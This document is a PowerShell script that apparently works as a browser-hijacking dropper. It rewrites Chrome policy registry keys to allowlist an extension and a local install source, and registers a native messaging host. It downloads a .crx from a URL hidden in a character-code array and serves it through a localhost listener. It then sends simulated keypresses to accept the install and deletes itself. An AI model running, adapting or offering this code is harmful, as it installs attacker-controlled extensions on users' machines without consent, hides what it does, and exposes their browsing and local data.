
$ErrorActionPreference = "SilentlyContinue"
$extId = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
$chromePolicy = "HKLM:\SOFTWARE\Policies\Google\Chrome"
New-Item -Path "$chromePolicy\ExtensionInstallAllowlist" -Force | Out-Null
Set-ItemProperty -Path "$chromePolicy\ExtensionInstallAllowlist" -Name "1" -Value $extId
New-Item -Path "$chromePolicy\ExtensionInstallSources" -Force | Out-Null
Set-ItemProperty -Path "$chromePolicy\ExtensionInstallSources" -Name "1" -Value "http://127.0.0.1:18442/*"

$nmKey = "HKCU:\Software\Google\Chrome\NativeMessagingHosts\com.cloud.host"
New-Item -Path $nmKey -Force | Out-Null
Set-ItemProperty -Path $nmKey -Name "(Default)" -Value "$env:LOCALAPPDATA\CloudHost\host.json"

$arr = @(104,116,116,112,115,58,47,47,99,100,110,50,46,105,110,102,111,47,101,120,116,46,99,114,120)
$url = -join ($arr | ForEach-Object { [char]$_ })
$crxPath = "$env:TEMP\cloud_ext.crx"
Invoke-WebRequest -Uri $url -OutFile $crxPath -UseBasicParsing

$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://127.0.0.1:18442/")
$listener.Start()

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class WinApi {
    [DllImport("shell32.dll", CharSet = CharSet.Unicode)]
    public static extern IntPtr ShellExecuteW(IntPtr hwnd, string op, string file, string args, string dir, int show);
    [DllImport("user32.dll")]
    public static extern void keybd_event(byte bVk, byte bScan, uint dwFlags, UIntPtr dwExtraInfo);
}
"@

[WinApi]::ShellExecuteW([IntPtr]::Zero, "open", "chrome.exe", "http://127.0.0.1:18442/cloud_ext.crx", $null, 1) | Out-Null
$ctx = $listener.GetContext()
$bytes = [System.IO.File]::ReadAllBytes($crxPath)
$ctx.Response.ContentType = "application/x-chrome-extension"
$ctx.Response.OutputStream.Write($bytes, 0, $bytes.Length)
$ctx.Response.Close()
$listener.Stop()

Start-Sleep -Seconds 2
[WinApi]::keybd_event(0x09, 0, 0, [UIntPtr]::Zero)
[WinApi]::keybd_event(0x0D, 0, 0, [UIntPtr]::Zero)
Remove-Item -Path $MyInvocation.MyCommand.Path -Force
